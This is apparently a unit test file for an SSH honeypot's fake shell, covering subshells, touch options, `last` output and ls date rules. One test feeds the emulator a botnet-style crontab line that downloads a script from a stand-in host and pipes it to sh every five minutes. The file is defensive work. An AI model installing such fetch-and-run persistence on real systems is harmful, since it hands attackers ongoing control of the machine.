"""Subshells, touch option arguments and the `last` kernel (PERSONA_ISSUES 6.3-6.5)."""

import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "Honeypot"))

import state_manager as sm  # noqa: E402


class Base(unittest.TestCase):
    def setUp(self):
        sm._log_unknown_command = lambda *a, **k: None
        sm._log_net_request = lambda *a, **k: None
        self.vfs = sm.create_session_vfs()

    def run_cmd(self, cmd):
        return sm.get_response(cmd, username="ubuntu", client_ip="185.234.219.72", client_port=63606, vfs=self.vfs)


class Subshell(Base):
    def test_botnet_crontab_line(self):
        line = "*/5 * * * * curl -fsSL http://update.example/s.sh | sh"
        self.assertEqual(self.run_cmd(f"(crontab -l 2>/dev/null; echo '{line}') | crontab -"), "")
        self.assertEqual(self.run_cmd("crontab -l"), line)

    def test_group_output_pipes_and_redirects(self):
        self.assertEqual(self.run_cmd("(echo a; echo b) | wc -l"), "2")
        self.assertEqual(self.run_cmd("(echo a)"), "a")
        self.assertEqual(self.run_cmd("(echo hi; echo there) > /tmp/o; cat /tmp/o"), "hi\nthere")
        self.assertEqual(self.run_cmd("echo 1; (echo 2; echo 3) | tail -1"), "1\n3")

    def test_cd_and_variables_do_not_leak(self):
        self.assertEqual(self.run_cmd("(cd /tmp; pwd); pwd"), "/tmp\n/home/ubuntu")
        self.assertEqual(self.run_cmd("x=1; (x=2; echo $x); echo $x"), "2\n1")

    def test_status_and_syntax_errors(self):
        self.assertEqual(self.run_cmd("(ls /nope) || echo failed").split("\n")[-1], "failed")
        self.assertEqual(self.run_cmd("(true) && echo ok"), "ok")
        self.assertEqual(self.run_cmd("(id"), "-bash: syntax error: unexpected end of file")
        self.assertEqual(self.run_cmd("echo $(echo a; echo b)"), "a b")


class Touch(Base):
    def test_reference_file_is_not_a_target(self):
        self.run_cmd("touch /tmp/.cache")
        self.assertEqual(self.run_cmd("touch -r /bin/ls /tmp/.cache"), "")
        self.assertEqual(self.run_cmd("ls -l /tmp/.cache").split()[5:8], self.run_cmd("ls -l /bin/ls").split()[5:8])
        self.assertEqual(self.run_cmd("touch --reference=/bin/ls /tmp/b"), "")
        self.assertEqual(self.run_cmd("touch -r /nope /tmp/a"),
                         "touch: failed to get attributes of '/nope': No such file or directory")

    def test_date_stamp_and_no_create(self):
        self.run_cmd("touch -d '2025-01-15 10:00' /tmp/d")
        self.assertIn(" Jan 15  2025 ", self.run_cmd("ls -l /tmp/d"))
        self.assertEqual(self.run_cmd("touch -d garbage /tmp/d"), "touch: invalid date format 'garbage'")
        self.run_cmd("touch -c /tmp/nope")
        self.assertIn("No such file", self.run_cmd("ls /tmp/nope"))
        self.assertEqual(self.run_cmd("touch -x f"),
                         "touch: invalid option -- 'x'\nTry 'touch --help' for more information.")
        self.assertEqual(self.run_cmd("touch /etc/x"), "touch: cannot touch '/etc/x': Permission denied")


class Last(Base):
    def test_reboot_line_uses_persona_kernel(self):
        reboot = [ln for ln in self.run_cmd("last").split("\n") if ln.startswith("reboot")]
        self.assertEqual(len(reboot), 1)
        self.assertIn(f" {self.run_cmd('uname -r')} ", reboot[0])


class LsDates(Base):
    """coreutils: dates older than six months (or in the future) show the year (6.11)."""

    def test_six_month_rule(self):
        from datetime import timedelta
        import persona_clock as pc
        now = pc.naive_now()
        recent = (now - timedelta(days=30)).strftime("%b %e %H:%M")
        old = (now - timedelta(days=200)).replace(hour=4, minute=12)
        future = now + timedelta(days=40)
        self.assertEqual(pc.ls_date(recent), recent)
        self.assertEqual(pc.ls_date(old.strftime("%b %e %H:%M")), f"{old:%b} {old.day:2d}  {old.year}")
        self.assertEqual(pc.ls_date("Jan 15  2025"), "Jan 15  2025")
        self.assertTrue(pc.ls_date(future.strftime("%b %e %H:%M")).endswith(str(now.year - 1))
                        or future.year != now.year)

    def test_seed_dates_keep_their_year(self):
        """The image files stay dated 2026 whenever the honeypot runs (e.g. Feb 2027)."""
        from datetime import datetime
        from unittest import mock
        import persona_clock as pc
        cases = {"2027-02-20 10:00": ("Feb 10  2026", "Mar  5  2026"),
                 "2026-04-01 10:00": ("Feb 10 04:12", "Mar  5 08:47")}
        for fake, expected in cases.items():
            with mock.patch.object(pc, "naive_now", lambda f=fake: datetime.strptime(f, "%Y-%m-%d %H:%M")):
                self.assertEqual((pc.ls_date(pc.SEED_SYSTEM), pc.ls_date(pc.SEED_HOME)), expected, fake)

    def test_ls_and_find_agree_and_new_files_show_time(self):
        ls_date = self.run_cmd("ls -l /etc/passwd").split()[5:8]
        find_date = self.run_cmd("find /etc/passwd -ls").split()[7:10]
        self.assertEqual(ls_date, find_date)
        self.run_cmd("touch /tmp/fresh")
        self.assertRegex(self.run_cmd("ls -l /tmp/fresh").split()[7], r"^\d\d:\d\d$")


if __name__ == "__main__":
    unittest.main()
